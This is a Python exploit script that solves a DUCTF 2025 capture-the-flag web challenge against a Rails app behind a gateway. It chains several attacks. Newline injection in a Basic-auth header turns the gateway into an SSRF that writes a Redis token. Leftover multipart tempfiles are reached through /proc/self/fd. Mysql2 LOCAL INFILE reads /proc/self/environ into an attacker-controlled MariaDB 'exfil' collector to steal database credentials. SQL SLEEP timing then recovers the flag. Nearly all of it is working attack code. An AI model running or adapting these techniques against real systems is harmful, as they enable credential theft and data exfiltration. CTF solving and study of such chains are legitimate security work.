#!/usr/bin/env python3
"""Solver for DUCTF 2025 -- off dah rails m8.

It needs an attacker-controlled MariaDB instance.  The README contains the
small local collector setup used for the reproduced run.
"""

import argparse
import base64
import json
import socket
import time
import warnings

warnings.filterwarnings("ignore", message="urllib3 .* doesn't match")

import pymysql
import requests


TOKEN_USER = "/hacker-user"
TOKEN_VALUE = "HTTP/1.1"
FLAG_PREFIX = "DUCTF{"


def plant_redis_token(host: str, port: int) -> None:
    """Use the gateway's malformed Basic-auth URL as a blind Redis request."""
    # Go accepts the LF while it is in the URL fragment.  The dot in its URL
    # rewrite regex does not cross it, leaving the Redis URL intact.
    credential = base64.b64encode(
        b"mr:fatmonke@127.0.0.1:6379/hacker-user#\n"
    ).decode()
    request = (
        "SET / HTTP/1.1\r\n"
        "Host: 127.0.0.1:1337\r\n"
        f"Authorization: Basic {credential}\r\n"
        "Content-Length: 0\r\n"
        "Connection: close\r\n\r\n"
    ).encode()
    with socket.create_connection((host, port), timeout=4) as sock:
        sock.sendall(request)
        # The gateway sends a 401 before falling through to the SSRF.  The
        # response is intentionally not used as an oracle.
        try:
            sock.recv(4096)
        except OSError:
            pass
    time.sleep(0.35)


class RackFdUploader:
    """Find each new Rack multipart tempfile without assuming an FD stride.

    The gateway leaks a varying number of connections while forwarding a
    request, so the next upload is not reliably ``old_fd + constant``.  The
    useful invariant is simpler: a new upload's descriptor is above the last
    one we successfully used.  After uploading, probe only forward from that
    point.  Older temporary JSON files can therefore never be mistaken for
    the freshly uploaded one.
    """

    def __init__(self, endpoint: str, auth: tuple[str, str], first_fd: int, search_window: int):
        self.endpoint = endpoint.rstrip("/")
        self.auth = auth
        self.next_fd = first_fd
        self.search_window = search_window
        self.http = requests.Session()

    def upload(self, configs: list[dict], timeout: float) -> None:
        # Rails parses this before discovering that /upload has no route.  The
        # unlinked tempfile remains open in Puma and becomes /proc/self/fd/N.
        uploaded = self.http.post(
            self.endpoint + "/upload",
            files=[
                (f"file{i}", (f"config{i}.json", json.dumps(config).encode(), "application/json"))
                for i, config in enumerate(configs)
            ],
            auth=self.auth,
            timeout=timeout,
        )
        if uploaded.status_code not in (400, 404):
            raise RuntimeError(f"unexpected upload status {uploaded.status_code}")

    def locate_next(self, timeout: float) -> tuple[requests.Response, int, float]:
        for fd in range(self.next_fd, self.next_fd + self.search_window):
            started = time.monotonic()
            result = self.http.post(
                self.endpoint + "/",
                json={"config": f"/proc/self/fd/{fd}"},
                auth=self.auth,
                timeout=timeout,
            )
            elapsed = time.monotonic() - started
            # The gateway maps Rails' 500 (a closed FD, socket, or other
            # non-JSON object) to 400.  Only the uploaded JSON reaches the
            # vulnerable controller's normal 200 path.
            if result.status_code == 200:
                self.next_fd = fd + 1
                return result, fd, elapsed
        raise RuntimeError("could not locate the uploaded Rack tempfile; enlarge --fd-window")

    def run(self, config: dict, timeout: float = 5.0) -> tuple[requests.Response, int, float]:
        self.upload([config], timeout)
        return self.locate_next(timeout)

    def run_batch(self, configs: list[dict], timeout: float) -> list[tuple[requests.Response, int, float]]:
        """Run several configs uploaded in one multipart parser invocation.

        Rack allocates their tempfiles consecutively.  This avoids sending a
        new upload between timing probes, which otherwise gives its garbage
        collector a chance to close a later tempfile before it is used.
        """
        self.upload(configs, timeout)
        return [self.locate_next(timeout) for _ in configs]


def mysql_constructor(**options: object) -> dict:
    return {"type": "Mysql2::Client", "arg": options}


def collector_rows(db: pymysql.Connection) -> list[bytes]:
    with db.cursor() as cursor:
        cursor.execute("SELECT data FROM leaks")
        return [bytes(row[0]) for row in cursor.fetchall()]


def leak_target_environment(uploader: RackFdUploader, collector: pymysql.Connection, args: argparse.Namespace) -> tuple[str, str]:
    with collector.cursor() as cursor:
        cursor.execute("TRUNCATE TABLE leaks")
    collector.commit()

    config = mysql_constructor(
        host=args.collector_target_host,
        port=args.collector_target_port,
        username=args.collector_user,
        password=args.collector_password,
        database=args.collector_database,
        local_infile=True,
        init_command="LOAD DATA LOCAL INFILE '/proc/self/environ' INTO TABLE leaks",
    )
    response, fd, _ = uploader.run(config)
    if response.status_code != 200:
        raise RuntimeError(f"environment collector failed via fd {fd}: {response.status_code}")
    time.sleep(0.25)
    rows = collector_rows(collector)
    if not rows:
        raise RuntimeError("collector received no environment row; adjust --first-fd")
    env = rows[-1].decode("latin1")
    values = dict(item.split("=", 1) for item in env.split("\0") if "=" in item)
    return values["DB_USER"], values["DB_PASSWORD"]


def flag_via_timing(uploader: RackFdUploader, db_user: str, db_password: str) -> str:
    """Recover two hexadecimal digits per request by encoding them as time.

    A conventional sixteen-way prefix probe needs up to 160 connections.  The
    stored flag suffix is hexadecimal, so MySQL can convert each two-digit
    chunk to 0..255 and sleep that many short ticks.  Five measured requests
    are enough for the ten-digit local test flag.
    """
    delay = 0.04
    suffix = ""

    # The first batch entry is a zero-sleep control.  Subtracting its observed
    # request cost is important: a few milliseconds of Rails/HTTP overhead is
    # enough to round a small encoded value up by one tick.
    configs = [mysql_constructor(
        host="127.0.0.1", port=3306, username=db_user, password=db_password,
        database="off_dah_rails_m8_production", init_command="SELECT SLEEP(0) FROM flag",
    )]
    for sql_offset in range(7, 17, 2):
        configs.append(mysql_constructor(
            host="127.0.0.1",
            port=3306,
            username=db_user,
            password=db_password,
            database="off_dah_rails_m8_production",
            init_command=(
                "SELECT SLEEP(CAST(CONV(SUBSTRING(flag, "
                f"{sql_offset}, 2), 16, 10) AS UNSIGNED) * {delay}) FROM flag"
            ),
        ))

    measurements = uploader.run_batch(configs, timeout=delay * 256 + 5)
    baseline = measurements[0][2]
    for sql_offset, (_, fd, elapsed) in zip(range(7, 17, 2), measurements[1:]):
        # The control request runs first, and later requests only add a small
        # positive scheduling cost.  A floor with a 0.15-tick cushion is less
        # biased than round() for the final, longest request in the batch.
        value = int((elapsed - baseline) / delay + 0.15)
        if not 0 <= value <= 255:
            raise RuntimeError(f"invalid timing value {value} at SQL offset {sql_offset} (fd {fd})")
        suffix += f"{value:02x}"
        print(f"      recovered: {FLAG_PREFIX}{suffix}")
    return FLAG_PREFIX + suffix + "}"


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=31341)
    parser.add_argument("--first-fd", type=int, default=13,
                        help="Puma descriptor used by the first Rack multipart tempfile")
    parser.add_argument("--fd-window", type=int, default=32,
                        help="how many increasing descriptors to try after each upload")
    parser.add_argument("--collector-target-host", default="collector", help="name reachable from the challenge container")
    parser.add_argument("--collector-target-port", type=int, default=3306)
    parser.add_argument("--collector-read-host", default="127.0.0.1")
    parser.add_argument("--collector-read-port", type=int, default=33306)
    parser.add_argument("--collector-user", default="exfil")
    parser.add_argument("--collector-password", default="exfil-pass")
    parser.add_argument("--collector-database", default="exfil")
    args = parser.parse_args()

    print("[1/4] turning the unauthenticated gateway into a Redis SET request")
    plant_redis_token(args.host, args.port)
    auth = (TOKEN_USER, TOKEN_VALUE)
    uploader = RackFdUploader(f"http://{args.host}:{args.port}", auth,
                              args.first_fd, args.fd_window)
    collector = pymysql.connect(
        host=args.collector_read_host,
        port=args.collector_read_port,
        user=args.collector_user,
        password=args.collector_password,
        database=args.collector_database,
        autocommit=False,
    )
    try:
        print("[2/4] reading the Rails process environment through Mysql2 LOCAL INFILE")
        db_user, db_password = leak_target_environment(uploader, collector, args)
        print(f"      database user: {db_user}")
        print("[3/4] encoding two hexadecimal digits per timing request")
        flag = flag_via_timing(uploader, db_user, db_password)
        print("[4/4] recovered flag")
        print(flag)
    finally:
        collector.close()


if __name__ == "__main__":
    main()
